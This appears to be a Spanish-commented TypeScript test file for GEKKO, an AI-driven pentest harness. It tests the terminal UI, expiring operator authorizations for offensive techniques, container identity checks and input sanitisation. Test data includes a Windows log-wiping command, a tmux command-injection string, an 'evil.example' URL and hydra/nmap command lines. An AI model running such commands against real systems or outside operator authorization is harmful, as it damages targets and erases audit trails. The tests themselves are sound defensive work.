            && t("{why}.\nSe detiene {name} ({id}): mueren tus shells y el puente SOCKS5 del operador.{network}{mode}\n¿Continuar?", { why: "x", name: "tb", id: "id", network: "", mode: "" }).includes("will die")
            && t("El contenedor {name} ({id}) ya está detenido: no se detiene nada.", { name: "tb", id: "id" }).includes("is already stopped"),
          "102-AC3: las confirmaciones inglesas distinguen futuro de estado ya detenido");
        } finally { setLanguage(before); rmSync(i18nTmp, { recursive: true, force: true }); }
      }
      req("REQ-TUI-033");
      const prefOv = renderPreferencesOverlay(DEFAULT_APPEARANCE, { ...DEFAULT_APPEARANCE, theme: "Claro" }, { selected: 0, query: "", searching: false, reviewing: false }, 74, 24, true, false);
      ok(prefOv.lines.map(plain).some((l) => l.includes("Preferencias de apariencia") && l.includes("1 cambio")) && prefOv.hits.length > 0 && filterAppearanceFields("tema").join() === "theme",
        "008-AC9: overlay de Preferencias muestra cambios pendientes, filtro y zonas clicables");
      const polBox = styleOverlayBox(["GEKKO · pre-autorización", "  › [x] modo AGRESIVO", "  ! aviso", "  q/esc cierra"], 60, DEFAULT_APPEARANCE, false);
      const polNc = styleOverlayBox(["GEKKO · pre-autorización", "  › [x] modo AGRESIVO"], 60, DEFAULT_APPEARANCE, true);
      ok(polBox.every((l) => vlen(l) === 60) && polBox[0].includes("\x1b[48;2;20;30;31m") && polBox[2].includes("\x1b[48;2;39;57;30m") && !polNc.join("").includes("\x1b"),
        "008-AC9: styleOverlayBox unifica los modales operativos con la paleta de pi-b y respeta NO_COLOR");
      // Click en tarjeta auto-colapsada (SESIÓN) abre al primer click y se mantiene abierta priorizando cursor
      const rLow = renderRail(stR, 48, 28, TH, U0, 1000);
      const sesHit = rLow.hits.find((h) => h.card === "sesion")!;
      const uiAfterClick = toggleAt(stR, U0, rLow.hits, sesHit.row + 1);
      const rAfter = renderRail(stR, 48, 28, TH, uiAfterClick, 1000);
      ok(sesHit.open === false && uiAfterClick.open.sesion === true && rAfter.hits.find((h) => h.card === "sesion")?.open === true,
        "008-AC6: click en una tarjeta auto-colapsada (SESIÓN) la abre al primer click y la prioriza");
      // KB muestra los archivos leídos/usados recientes además de los totales
      const rtKb = newRuntime(0);
      recordKb(rtKb.kb, "/repo", (p) => p, "read", "/repo/kb/techniques/sqli.md", 1000, "main");
      const kbRows = buildPanelState(rtKb, {}, 2000).cards.find((c) => c.id === "kb")!.rows;
      ok(kbRows.some((r) => r.label === "techniques/sqli.md" && r.value === "×1"),
        "008-AC3: la card KB muestra los archivos leídos y usados recientes además de los totales");
    }
  }

  {
    req("REQ-TUI-031");
    const prefs = { ...DEFAULT_APPEARANCE, theme: "Claro" as const };
    const roles = { accent: "\x1b[38;2;21;64;72m", border: "\x1b[38;2;44;66;69m" };
    const state = buildPanelState(newRuntime(0), { prefs }, 0);
    state.theme.roles = roles;
    const ui = { selected: 0, query: "", searching: false, reviewing: false };
    const body = policyOverlayBody(policyRows("default", [], 0), viewRows(true, 60), 0,
      { label: "toolbox · lista", hint: "fixture", action: "none" },
      { label: "salida: sólo scope", hint: "fixture", action: "none" });
    for (const width of [54, OPERATOR_OVERLAY_WIDTH]) {
      const policy = renderPolicyOverlay(body, width, prefs, false, roles);
      const summary = renderSummaryOverlay(state, width, 24);
      const settings = renderPreferencesOverlay(prefs, prefs, ui, width, 24, false, false, roles).lines;
      const panels = [policy, summary, settings];
      ok(panels.every((lines) => lines.length <= 24 && lines.every((line) => vlen(line) === width)
        && lines[0] === policy[0] && lines[0].includes(roles.border)
        && plain(lines[1]).startsWith("│ GEKKO  /  ") && lines[1].includes(roles.accent)
        && plain(lines.at(-1)!).startsWith("└")), `REQ-TUI-031: borde, cabecera, paleta y ancho compartidos a ${width} columnas`);
      ok(/q\/esc/i.test(plain(policy.at(-2)!)) && plain(summary.at(-2)!).includes("Esc Volver")
        && plain(settings.at(-2)!).includes("Enter Guardar") && plain(settings.at(-2)!).includes("Esc Cancelar"),
      `REQ-TUI-031: los tres pies permanecen visibles a ${width} × 24`);
      ok(policy.some((line) => /lateral: fuera de scope (bloqueado|se bloquea siempre)[^…]*│$/.test(plain(line))),
        `REQ-TUI-031: el aviso de bloqueo fuera de scope se lee completo a ${width} columnas`);
    }
    const monochrome = [renderPolicyOverlay(body, 76, prefs, true, roles),
      renderSummaryOverlay({ ...state, theme: { ...state.theme, noColor: true } }, 76, 24),
      renderPreferencesOverlay(prefs, prefs, ui, 76, 24, false, true, roles).lines];
    ok(monochrome.every((lines) => lines[1].startsWith("│ GEKKO  /  ") && lines.every((line) => !line.includes("\x1b"))),
      "REQ-TUI-031: NO_COLOR conserva la estructura y elimina los escapes ANSI del marco y el contenido");
    const narrow = renderPreferencesOverlay(DEFAULT_APPEARANCE, prefs, ui, 46, 24, false, false, roles);
    ok(!narrow.lines[1].includes(roles.accent) && narrow.lines[1].includes("\x1b[48;2;237;242;235m"),
      "REQ-TUI-031: la vista previa usa la paleta completa del tema elegido");
    const actions = narrow.hits.filter((h) => h.kind === "action");
    ok(actions.map((h) => plain(narrow.lines[h.y]).slice(h.x, h.end)).join("|") === "R Revisar|Enter Guardar|Esc Cancelar"
      && narrow.hits.filter((h) => h.kind === "field").every((field) => narrow.hits.filter((h) => h.y === field.y && h.kind === "choice").every((choice) => field.end <= choice.x)),
      "REQ-TUI-031: a 46 columnas las zonas clicables coinciden con el pie y no solapan las opciones");
  }

  {
    req("REQ-TUI-032");
    const variants: Array<[AppearanceTheme, string, string]> = [
      ["Oscuro", "fg=#e7efec,bg=#141e1f", "\x1b[48;2;20;30;31m"],
      ["Claro", "fg=#14231f,bg=#edf2eb", "\x1b[48;2;237;242;235m"],
      ["Violeta", "fg=#e7efec,bg=#1b1828", "\x1b[48;2;27;24;40m"],
    ];
    for (const [theme, style, bg] of variants) {
      const state = buildPanelState(newRuntime(0), { prefs: { ...DEFAULT_APPEARANCE, theme } }, 0);
      const line = renderPanelFocusBar(state, 80);
      ok(tmuxConsoleStyle(theme) === style && line.startsWith(bg) && renderShortcutsBar(state, 80).line.startsWith(bg),
        `REQ-TUI-032: consola, atajos y foco toman el fondo de ${theme}`);
      ok(vlen(line) === 80 && plain(line).includes("Panel activo") && plain(line).includes("Esc Volver"),
        `REQ-TUI-032: el foco de F2 se reconoce por texto y muestra sus atajos en ${theme}`);
    }
    const mono = buildPanelState(newRuntime(0), { prefs: { ...DEFAULT_APPEARANCE, theme: "Sin color" } }, 0);
    ok(tmuxConsoleStyle("Sin color") === "" && !renderPanelFocusBar(mono, 80).includes("\x1b")
      && plain(renderPanelFocusBar(mono, 80)).includes("Panel activo"), "REQ-TUI-032: Sin color conserva el foco y no propone una paleta de consola");
  }

  // ── spec 058: duración de las nuevas autorizaciones (REQ-ADM-015, REQ-ADM-006) y remanente por técnica (REQ-TUI-030) ──
  {
    const T0 = 1_700_000_000_000, MIN = 60000;
    req("REQ-ADM-015");
    ok(["", "0", "-5", "abc", "1.5", "60abc", " ", "+60", "1e3", "0x10", "99999999999", undefined].every((v) => policyMinsFromEnv(v) === 60), "REQ-ADM-015: GEKKO_POLICY_MINS ausente, 0, negativo, decimal o no numérico cae a 60 (nunca crea permisos ya vencidos)");
    ok(policyMinsFromEnv("1") === 1 && policyMinsFromEnv("45") === 45 && policyMinsFromEnv(" 90 ") === 90 && policyMinsFromEnv("480") === 480, "REQ-ADM-015: un entero >= 1 se acepta tal cual");
    ok(J0(durationOptions(60)) === J0([60, 240, 480, "sesion"]) && J0(durationOptions(240)) === J0([60, 240, 480, "sesion"]) && J0(durationOptions(480)) === J0([60, 240, 480, "sesion"]), "REQ-ADM-015: el ciclo base es 60m, 4h, 8h, sesión (un preset no se repite)");
    ok(J0(durationOptions(90)) === J0([90, 60, 240, 480, "sesion"]), "REQ-ADM-015: un GEKKO_POLICY_MINS fuera de los presets entra como opción inicial propia");
    const walk = (start: number | "sesion", env: number) => { const seen: (number | "sesion")[] = [start]; for (let i = 0; i < 5; i++) seen.push(nextDuration(seen[i], env)); return J0(seen); };
    ok(walk(60, 60) === J0([60, 240, 480, "sesion", 60, 240]) && walk(90, 90) === J0([90, 60, 240, 480, "sesion", 90]), "REQ-ADM-015: el selector cicla y vuelve al principio (con y sin valor propio)");
    ok(nextDuration(7, 60) === 60, "REQ-ADM-015: un valor ajeno al ciclo vuelve a la primera opción");
    ok(durationLabel(60) === "60m" && durationLabel(240) === "4h" && durationLabel(480) === "8h" && durationLabel(90) === "90m" && durationLabel(120) === "2h" && durationLabel("sesion") === "sesión", "REQ-ADM-015: las etiquetas son 60m, 4h, 8h, sesión (y minutos propios)");
    ok(untilFor("lateral", 60, T0) === T0 + 60 * MIN && untilFor("lateral", 240, T0) === T0 + 240 * MIN && untilFor("lateral", "sesion", T0) === Number.MAX_SAFE_INTEGER, "REQ-ADM-015: el `until` es now + minutos, y sesión = Number.MAX_SAFE_INTEGER");
    ok(untilFor("bruteforce", "sesion", T0) === T0 + 480 * MIN && untilFor("bruteforce", "sesion", T0) < SESSION_UNTIL && BRUTEFORCE_MAX_MINS === 480, "REQ-ADM-015 (D1): con el selector en sesión, bruteforce se topea a now + 8 h, nunca MAX_SAFE_INTEGER");
    ok(untilFor("bruteforce", 60, T0) === T0 + 60 * MIN && untilFor("bruteforce", 480, T0) === T0 + 480 * MIN, "REQ-ADM-015 (D1): con minutos el tope de bruteforce no cambia nada");
    const onSes = toggleTechnique([], "lateral", T0, "sesion"), bfSes = toggleTechnique([], "bruteforce", T0, "sesion");
    ok(onSes[0].until === SESSION_UNTIL && Number.isSafeInteger(onSes[0].until) && JSON.parse(JSON.stringify(onSes))[0].until === SESSION_UNTIL && Number.isFinite(onSes[0].until), "REQ-ADM-015: `sesión` es un entero seguro y finito que sobrevive JSON.stringify (nunca Infinity, que serializaría a null)");
    ok(bfSes[0].until === T0 + 480 * MIN && policyChecked(bfSes, "bruteforce", T0 + 479 * MIN) && !policyChecked(bfSes, "bruteforce", T0 + 481 * MIN), "REQ-ADM-015 (D1): bruteforce tildado en sesión vence a las 8 h");
    ok(policyChecked(onSes, "lateral", T0 + 1000 * 60 * 24 * MIN) && toggleTechnique([], "lateral", T0, 60)[0].until === T0 + 60 * MIN, "REQ-ADM-015: toggleTechnique con un número de minutos sigue dando now + mins");
    const a60 = toggleTechnique([], "lateral", T0, 60), a60Json = J0(a60), withLong = toggleTechnique(a60, "persistence", T0 + MIN, "sesion");
    ok(J0(a60) === a60Json && withLong.find((a) => a.action === "lateral")!.until === a60[0].until && withLong.find((a) => a.action === "persistence")!.until === SESSION_UNTIL, "REQ-ADM-015: cambiar la duración y tildar OTRA técnica no renueva ni extiende la ya tildada (su until queda igual; la lista no se muta)");
    ok(toggleTechnique(a60, "lateral", T0 + MIN, "sesion").length === 0, "REQ-ADM-015: tildar de nuevo una técnica vigente la apaga: nunca la extiende");
    ok(toggleTechnique(a60, "lateral", T0 + 61 * MIN, "sesion")[0].until === SESSION_UNTIL, "REQ-ADM-015: una técnica ya vencida se tilda como nueva, con la duración vigente");
    // el selector es una fila de vista, nunca una PolicyKey
    const noDur = viewRows(true), withDur = viewRows(true, 90);
    ok(J0(noDur) === J0(viewRows(true, undefined)) && noDur.length === 1 && noDur[0].key === "mirror", "REQ-ADM-015: sin el argumento de duración viewRows es el de siempre (una fila: espejo)");
    ok(withDur.length === 2 && withDur[0].key === "mirror" && withDur[1].key === "duration" && withDur[1].cycle === true && withDur[1].checked === false && withDur[1].label.includes("90m") && /tope 8 h/.test(withDur[1].hint) && /no renueva/.test(withDur[1].hint), "REQ-ADM-015: con duración viewRows suma la fila `duration` (de vista, sin casilla) cuya pista dice «no renueva» y «tope 8 h»");
    req("REQ-ADM-006");
    ok(!policyRows("default", [], 0).some((r) => /dura|duration|sesion/i.test(r.key + r.label)) && !POLICY_TECHNIQUES.some((t) => /dura|duration|sesion/i.test(t.key + t.label)), "REQ-ADM-006: el selector de duración no es una PolicyKey ni una técnica tildable (policyRows no lo tiene)");
    const prD = policyRows("default", [], 0), nT = prD.length;
    const bodyDur = policyOverlayBody(prD, viewRows(true, "sesion"), nT + 1);
    ok(bodyDur.some((l) => l.includes("› ↻ duración de las nuevas autorizaciones: sesión")) && !bodyDur.some((l) => /\[[ x]\] duración/.test(l)) && bodyDur.some((l) => /tope 8 h/.test(l)), "REQ-ADM-006: el overlay dibuja el selector sin casilla (↻), seleccionable, con su pista");
    ok(bodyDur.filter((l) => l.includes("›")).length === 1 && policyOverlayBody(prD, viewRows(true, 60), 1).some((l) => l.includes("↻ duración de las nuevas autorizaciones: 60m")), "REQ-ADM-006: una sola fila marcada y la etiqueta sigue al selector");
    ok(policyOverlayBody(prD, viewRows(true), 1).length === 22 && !policyOverlayBody(prD, viewRows(true), 1).some((l) => /duración/.test(l)), "REQ-ADM-006: sin selector el cuerpo del overlay es el de siempre");
    // piso duro: ninguna duración alcanza DoS, destructivo ni log-cleanup
    ok(!POLICY_TECHNIQUES.some((t) => (t.key as string) === "dos" || (t.key as string) === "destructive" || t.key === "log-cleanup") && admitChange("aggressive", "wevtutil cl Security", toggleTechnique([], "log-cleanup", T0, "sesion"), T0, true).action === "confirm", "REQ-ADM-006: con duración sesión log-cleanup sigue siendo siempre-confirm y DoS/destructivo no son casillas");
    // runtime: el selector vive en runtime y vuelve a GEKKO_POLICY_MINS
    req("REQ-ADM-015");
    const rtD = newRuntime(0);
    ok(currentDuration(rtD, undefined) === 60 && currentDuration(rtD, "90") === 90 && currentDuration(rtD, "0") === 60, "REQ-ADM-015: sin elección el selector arranca en GEKKO_POLICY_MINS validado (>= 1)");
    rtD.policyDuration = "sesion";
    ok(currentDuration(rtD, "90") === "sesion", "REQ-ADM-015: una elección del operador manda sobre GEKKO_POLICY_MINS");
    resetPolicyDuration(rtD, "90");
    ok(rtD.policyDuration === 90, "REQ-ADM-015: resetPolicyDuration (session_start) vuelve a GEKKO_POLICY_MINS");
    resetPolicyDuration(rtD, "0");
    ok(rtD.policyDuration === 60, "REQ-ADM-015: GEKKO_POLICY_MINS=0 en el reinicio cae a 60");
    // panel.json: un until de sesión sobrevive a JSON.stringify y a parsePanelState
    const rtP = newRuntime(0);
    rtP.auth = [{ target: "*", action: "lateral", until: SESSION_UNTIL }, { target: "*", action: "bruteforce", until: T0 + 480 * MIN }];
    const stP = buildPanelState(rtP, {}, T0), parsedP = parsePanelState(JSON.stringify(stP));
    ok(parsedP.ok && J0(parsedP.state) === J0(stP) && J0(rtP.auth).includes(String(SESSION_UNTIL)) && JSON.parse(J0(rtP.auth))[0].until === SESSION_UNTIL, "REQ-ADM-015: el estado con una autorización de sesión pasa por JSON.stringify y parsePanelState sin cambios");

    req("REQ-TUI-030");
    const authR: Authorization[] = [
      { target: "*", action: "lateral", until: T0 + 37 * MIN }, { target: "*", action: "persistence", until: SESSION_UNTIL },
      { target: "10.0.0.1", action: "account", until: T0 + 125 * MIN }, { target: "*", action: "cred-dump", until: T0 - 1 },
      { target: "*", action: "binary-upload", until: T0 + 90 * 1000 }, { target: "*", action: "password", until: T0 + 4 * 60 * MIN },
    ];
    const boardA = techniqueBoard("aggressive", authR, T0), boardD = techniqueBoard("default", authR, T0);
    ok(boardA.includes("  ✓ lateral · 37m") && boardA.includes("  ✓ persistence · sesión") && boardA.includes("  ✓ account (10.0.0.1) · 2h5m") && boardA.includes("  ✓ binary-upload · 2m") && boardA.includes("  ✓ password · 4h"),
      "REQ-TUI-030: cada técnica con autorización vigente lleva su remanente (37m, sesión, 2h5m, redondeo hacia arriba, 4h)");
    ok(boardA.includes("  ? cred-dump") && !boardA.some((l) => l.includes("cred-dump") && l.includes("·")) && boardD.includes("  ? lateral · 37m") && !boardA.some((l) => /bruteforce.*·/.test(l)), "REQ-TUI-030: una autorización vencida o ausente no muestra tiempo, y en DEFAULT la técnica tildada muestra su remanente con `?`");
    ok(boardA.length === POLICY_TECHNIQUES.length + ALWAYS_CONFIRM.length && boardA.length <= ROW_CAP.tecnicas && ROW_CAP.tecnicas === 10, "REQ-TUI-030: el remanente no agrega filas: sigue una por técnica, dentro de ROW_CAP.tecnicas = 10");
    ok(remainingLabel(T0 + 1, T0) === "1m" && remainingLabel(T0 + 59 * MIN, T0) === "59m" && remainingLabel(T0 + 59 * MIN + 1, T0) === "1h" && remainingLabel(T0 + 3 * 60 * MIN, T0) === "3h" && remainingLabel(T0 + 5000 * 60 * MIN, T0) === ">999h" && remainingLabel(SESSION_UNTIL, T0) === "sesión", "REQ-TUI-030: remainingLabel redondea hacia arriba, usa h/m y dice sesión para MAX_SAFE_INTEGER");
    const prR = policyRows("default", authR, T0), latR = prR.find((r) => r.key === "lateral")!, cdR = prR.find((r) => r.key === "cred-dump")!;
    ok(latR.remaining === "37m" && prR.find((r) => r.key === "persistence")!.remaining === "sesión" && cdR.remaining === undefined && !("remaining" in prR.find((r) => r.key === "bruteforce")!), "REQ-TUI-030: policyRows lleva `remaining` sólo en las tildadas y vigentes (la de target específico no es una casilla)");
    const bodyR = policyOverlayBody(prR, viewRows(true, 60), 0);
    ok(bodyR.some((l) => l.includes(`[x] ${latR.label} · 37m`)) && bodyR.some((l) => l.includes("· sesión")) && bodyR.some((l) => l.includes(`[ ] ${cdR.label}`) && !l.includes("·")), "REQ-TUI-030: el overlay /gekko-policy muestra `[x] técnica · 37m` / `· sesión` y nada en las destildadas");
    const dl = panelDetailLines({ scope: [], auth: authR, destructive: false, lastBlock: null, shells: [], guard: { present: true, ok: true }, kb: { uniqueFilesRead: 0, totalQueries: 0 }, mode: "aggressive" }, T0, 80);
    ok(dl.some((l) => l.includes("✓ lateral · 37m")) && dl.some((l) => l.includes("✓ persistence · sesión")), "REQ-TUI-030: /gekko-panel (panelDetailLines) muestra el remanente por técnica activa");
    const rtR = newRuntime(0); rtR.auth = authR; rtR.mode.effective = "aggressive";
    const stR = buildPanelState(rtR, {}, T0), cardT = stR.cards.find((c) => c.id === "tecnicas")!;
    ok(cardT.rows.length === 9 && cardT.rows.some((r) => r.label === "lateral · 37m" && r.glyph === "✓") && cardT.rows.some((r) => r.label === "persistence · sesión") && cardT.summary.startsWith("✓ ") && !cardT.summary.includes("·"), "REQ-TUI-030: la tarjeta TÉCNICAS lleva el remanente en la etiqueta de la fila y el resumen sigue siendo sólo los nombres");
    for (const w of [24, 36, 60]) {
      const rail = renderRail(stR, w, 60, {}, { open: { tecnicas: true } }, T0).lines;
      ok(rail.every((l) => vlen(l) <= w) && !rail.some((l) => /\+\d+ más/.test(l)) && rail.some((l) => l.includes("lateral · 37m")), `REQ-TUI-030: renderRail a ${w} columnas respeta el ancho, no corta filas y dibuja «lateral · 37m»`);
    }
  }

  // ── spec 058: /gekko-mirrors — decisiones puras y recorrido completo con dobles (REQ-TMUX-019, REQ-TMUX-011) ──
  {
    req("REQ-TMUX-019");
    ok(MIRROR_LIST_FORMAT === "#{window_id}\t#{@gekko_mirror}\t#{@gekko_mirror_sid}" && mirrorSidMark("/tmp/s/a", "$3") === "/tmp/s/a:$3", "REQ-TMUX-019: el formato de list-windows trae window_id, @gekko_mirror y @gekko_mirror_sid, y la marca de shell es `<serverId>:<sessionId>`");
    const listing = ["@1\t4242\t/tmp/s/a:$3", "@2\t\t", "@3\t999\t/tmp/s/b:$4", "sin tabs", "@x\t1\t2", "@4\t4242\t/tmp/s/c:$5\textra", "@5\t4242\t/tmp/s/d:$6\r", "", "@6\tabc\t/tmp/s/e:$7"].join("\n");
    const wins = parseMirrorWindows(listing);
    ok(J0(wins.map((w) => w.windowId)) === J0(["@1", "@2", "@3", "@5", "@6"]) && wins[3].sid === "/tmp/s/d:$6", "REQ-TMUX-019: parseMirrorWindows sólo acepta líneas `@id<TAB>marca<TAB>sid` (ni sin tabs, ni id inválido, ni de más)");
    const sh = [{ key: "a", sid: "/tmp/s/a:$3" }, { key: "b", sid: "/tmp/s/b:$4" }, { key: "c", sid: "/tmp/s/c:$5" }, { key: "e", sid: "/tmp/s/e:$7" }];
    ok(J0(mirrorsToReopen(sh, wins, 4242)) === J0(["b", "c", "e"]), "REQ-TMUX-019: sólo una ventana con la marca de ESTE Pi cubre su shell; la de otro pid (999), la sin marca y la de marca no numérica no la cubren");
    ok(J0(mirrorsToReopen(sh, wins, 4242, new Set(["/tmp/s/c:$5"]))) === J0(["b", "e"]) && J0(mirrorsToReopen(sh, [], 4242)) === J0(["a", "b", "c", "e"]) && mirrorsToReopen([], wins, 4242).length === 0, "REQ-TMUX-019: lo que ya se está abriendo no se duplica, sin ventanas se abren todas y sin shells no se abre nada");
    ok(mirrorDecision({ created: true, inTmux: true, tui: true, enabled: true, socketPath: "/tmp/s/a", sessionId: "$3" }).open && !mirrorDecision({ created: true, inTmux: false, tui: true, enabled: true, socketPath: "/tmp/s/a", sessionId: "$3" }).open && !mirrorDecision({ created: true, inTmux: true, tui: true, enabled: true, socketPath: "?", sessionId: "$3" }).open, "REQ-TMUX-019: forzando enabled (acción del operador) se abre; sin tmux o con socket `?` no");
  }

  // ── spec 012: la URL del visor de informes en la card HALLAZGOS (REQ-TUI-027) ──
  {
    req("REQ-TUI-027");
    const URL_OK = "http://127.0.0.1:65535/", rt24 = newRuntime(0), fc24 = countFindings('{"status":"confirmed"}');
    const hall = (u: unknown, f: typeof fc24 | null = fc24) =>
      buildPanelState(rt24, { findings: f, reportUrl: u as string }, 1000).cards.find((c) => c.id === "hallazgos");
    const withUrl = hall(URL_OK)!;
    const railTxt = renderRail(buildPanelState(rt24, { findings: fc24, reportUrl: URL_OK }, 1000), 36, 60, {}, { open: { hallazgos: true } }, 1000).lines;
    ok(withUrl.rows.length === 8 && withUrl.rows[7].label === "visor" && withUrl.rows[7].value === URL_OK && railTxt.some((l) => l.includes(URL_OK)),
      "con hallazgos y URL válida la card lleva la fila «visor» y el rail a 36 columnas dibuja la URL completa");
    ok([undefined, null, ""].every((u) => hall(u)!.rows.length === 7 && !hall(u)!.rows.some((r) => r.label === "visor")), "sin URL (ausente, null, vacía) la card conserva sus siete filas");
    const bad24 = ["http://localhost:4355/", "https://127.0.0.1:4355/", "http://127.0.0.1:4355", "http://127.0.0.1:4355/w/x/", "http://127.0.0.1:99999/",
      "http://127.0.0.1:0/", "http://evil.example/", " http://127.0.0.1:4355/", "http://127.0.0.1:4355/\n", "http://127.0.0.1:43\x1b[2J55/", "http://127.0.0.1:4355/\x07", 123, {}, undefined];
    ok(bad24.every((u) => validReportUrl(u) === null && hall(u)!.rows.length === 7), "URL que no es exactamente http://127.0.0.1:<puerto 1-65535>/ → validReportUrl null y ninguna fila");
    ok(railTxt.some((l) => l.includes("remediado")) && !railTxt.some((l) => l.includes("más")), "spec 024: las 8 filas de HALLAZGOS (siete estados y visor) caben en DEFAULT_ROW_CAP sin recorte");
    ok(validReportUrl(URL_OK) === URL_OK && validReportUrl("http://127.0.0.1:1/") === "http://127.0.0.1:1/", "los puertos 1 y 65535 son válidos");
    const s24 = buildPanelState(rt24, { findings: fc, reportUrl: URL_OK }, 1);
    const t24 = JSON.stringify(s24) + s24.cards.map((c) => [c.title, c.right, c.summary, ...c.rows.flatMap((r) => [r.label, r.value])].join("|")).join("\n");
    ok(!t24.includes("CANARY") && t24.includes(URL_OK), "REQ-TUI-018 sigue valiendo con URL: ningún canario del ledger llega al JSON ni a las cards");
    ok(!buildPanelState(rt24, { findings: null, reportUrl: URL_OK }, 1).cards.some((c) => c.id === "hallazgos"), "sin ledger no hay card HALLAZGOS aunque la URL sea válida");
    const seen: string[] = [];
    const io24: PanelIo = {
      theme: () => ({ appearance: "dark", noColor: false, roles: {} }), ledger: () => null, gitRefresh: () => {}, git: () => null, compaction: () => false,
      workspace: () => null, reportUrl: () => { seen.push("reportUrl"); return URL_OK; }, usage: () => ({ pct: null, window: null, model: "m", branch: "b" }),
      write: () => {}, mountBar: () => {},
    };
    ok(panelTick(false, io24, rt24, 1) === null && seen.length === 0, "sin TUI panelTick no invoca io.reportUrl");
    panelTick(true, io24, rt24, 2);
    ok(seen.length === 1, "con TUI panelTick sí consulta io.reportUrl (el caso sin TUI no es vacuo)");
  }

  req("REQ-ADM-014");
  // ── scriptRefs: qué archivos ejecuta directamente un comando (el guard lee su cuerpo) ──
  const refs = (c: string) => JSON.stringify(scriptRefs(c));
  for (const [c, want] of [
    ["bash scripts/x.sh", ["scripts/x.sh"]], ["sh -x a.sh", ["a.sh"]], ["bash -eu a.sh", ["a.sh"]], ["./x.sh", ["./x.sh"]],
    ["/abs/x.sh arg", ["/abs/x.sh"]], ["source a.sh", ["a.sh"]], [". a.sh", ["a.sh"]], ["timeout 5 bash a.sh", ["a.sh"]],
    ["sudo -u svc bash a.sh", ["a.sh"]], ["echo hi; bash a.sh", ["a.sh"]], ["/bin/bash a.sh", ["a.sh"]],
    ["sudo -n bash a.sh", ["a.sh"]], ["sudo -n ./x.sh", ["./x.sh"]], ["bash -o pipefail a.sh", ["a.sh"]], ["/usr/bin/env bash a.sh", ["a.sh"]],
    ["if true; then bash a.sh; fi", ["a.sh"]], ["for i in 1; do bash a.sh; done", ["a.sh"]], ["eval \"bash a.sh\"", ["a.sh"]], ["xargs -n 1 bash a.sh", ["a.sh"]],
    ["bash -c \"echo hi\"", []], ["bash -xc 'hydra x'", []], ["cat x.sh", []], ["less x.sh", []], ["grep hydra x.sh", []], ["ls", []],
    ["python3 /opt/x.py", []], ["nmap -p80 10.0.0.9", []],
  ] as [string, string[]][]) ok(refs(c) === JSON.stringify(want), `scriptRefs(${JSON.stringify(c)}) = ${refs(c)}`);

  // ── spec 014: estado y decisión de `session_new` en toolbox (REQ-TBX-009, parte pura) ──
  {
    req("REQ-TBX-009");
    ok(J0(newRuntime(0).exec) === J0({ state: null, reason: "" }) && J0(runtime.exec) !== undefined, "REQ-TBX-009: el runtime nuevo trae `exec` con estado null y motivo vacío, junto a `mirror`");
    ok(["lista", "levantando", "caída", null].every((st) => execSessionDecision("os", { state: st as any, reason: "x" }).ok) && execSessionDecision("os", undefined).ok, "REQ-TBX-009: en os `session_new` siempre sigue, sea cual sea el estado");
    ok(execSessionDecision("toolbox", { state: "lista", reason: "" }).ok, "REQ-TBX-009: en toolbox `lista` sigue");
    for (const st of ["levantando", "caída"] as const) {
      const d = execSessionDecision("toolbox", { state: st, reason: "no hay imagen" });
      ok(!d.ok && d.note.includes(st) && d.note.includes("no hay imagen") && /avisa al operador/.test(d.note) && /no la crees en el host/.test(d.note), `REQ-TBX-009: en toolbox ${st} falla nombrando el estado y el motivo, y manda parar y avisar sin crearla en otro lado`);
    }
    const dNull = execSessionDecision("toolbox", { state: null, reason: "" }), dOld = execSessionDecision("toolbox", undefined);
    ok(!dNull.ok && !dOld.ok, "REQ-TBX-009: en toolbox sin estado (null o un singleton viejo sin el campo) falla cerrado");
    const hostile = execSessionDecision("toolbox", { state: "caída", reason: "x\x1b[2J\n#[bg=red]#(id)\r" + "y".repeat(500) });
    ok(!hostile.ok && !/[\x00-\x1f\x7f-\x9f]/.test(hostile.note) && !/#[\[(]/.test(hostile.note) && hostile.note.length < 400, "REQ-TBX-009: el motivo (viene de docker) sale sin controles, sin estilo de tmux y acotado");
  }

  // ── spec 014: estado al cargar y comprobación de identidad antes de crear (REQ-TBX-009, parte pura) ──
  {
    req("REQ-TBX-009");
    const ID = "ab".repeat(32), idle = { state: null, reason: "" } as const;
    ok(execStateAtLoad(idle, "toolbox", ID).state === "lista" && execStateAtLoad(undefined, "toolbox", ID).state === "lista", "REQ-TBX-009: al cargar en toolbox con un ID de 64 hex el estado pasa a `lista` (también con un runtime viejo sin `exec`)");
    for (const bad of [undefined, "", "gekko-tb-acme", "A".repeat(64), ID.slice(1)]) {
      const st = execStateAtLoad(idle, "toolbox", bad);
      ok(st.state === "caída" && st.reason !== "", `REQ-TBX-009: al cargar en toolbox sin un ID válido el estado es \`caída\` con motivo (${JSON.stringify(bad)})`);
    }
    ok(execStateAtLoad(idle, "os", ID).state === null && execStateAtLoad(undefined, "os", undefined).state === null, "REQ-TBX-009: en os el estado sigue siendo null");
    const written = { state: "levantando", reason: "x" } as const;
    ok(execStateAtLoad(written, "toolbox", ID) === written && execStateAtLoad({ state: "caída", reason: "y" }, "toolbox", ID).state === "caída" && execStateAtLoad(written, "os", ID) === written, "REQ-TBX-009: nunca pisa un estado ya escrito; llamarla otra vez no cambia nada");
    const again = execStateAtLoad(idle, "toolbox", ID);
    ok(execStateAtLoad(again, "toolbox", ID) === again, "REQ-TBX-009: es idempotente");
    ok(containerIdentityVerdict(`${ID} true\n`, ID).ok, "REQ-TBX-009: `<ID> true` es la identidad esperada");
    const other = "cd".repeat(32);
    for (const [out, why] of [[`${other} true\n`, "otro ID"], [`${ID} false\n`, "detenido"], ["", "vacío"], [`${ID}`, "sin estado"], [`${ID} true extra`, "salida de más"], [`${ID}\n${ID} true`, "dos líneas"], [`x${ID} true`, "ID con prefijo"], [` ${other} true`, "otro ID con espacio"]] as [string, string][]) {
      const v = containerIdentityVerdict(out, ID);
      ok(!v.ok && v.note !== "", `REQ-TBX-009: la comprobación de identidad rehúsa ${why}`);
    }
  }

  // ── spec 014: lugar por shell (REQ-TBX-011, parte pura) ──
  {
    req("REQ-TBX-011");
    const A = "ab".repeat(32), B = "cd".repeat(32);
    const os = { mode: "os" } as const, tbA = { mode: "toolbox", container: A } as const, tbB = { mode: "toolbox", container: B } as const;
    ok(samePlace(os, { mode: "os" }) && samePlace(tbA, { mode: "toolbox", container: A }) && !samePlace(os, tbA) && !samePlace(tbA, tbB), "REQ-TBX-011: el lugar es el modo y, en toolbox, el contenedor: uno reemplazado es otro lugar");
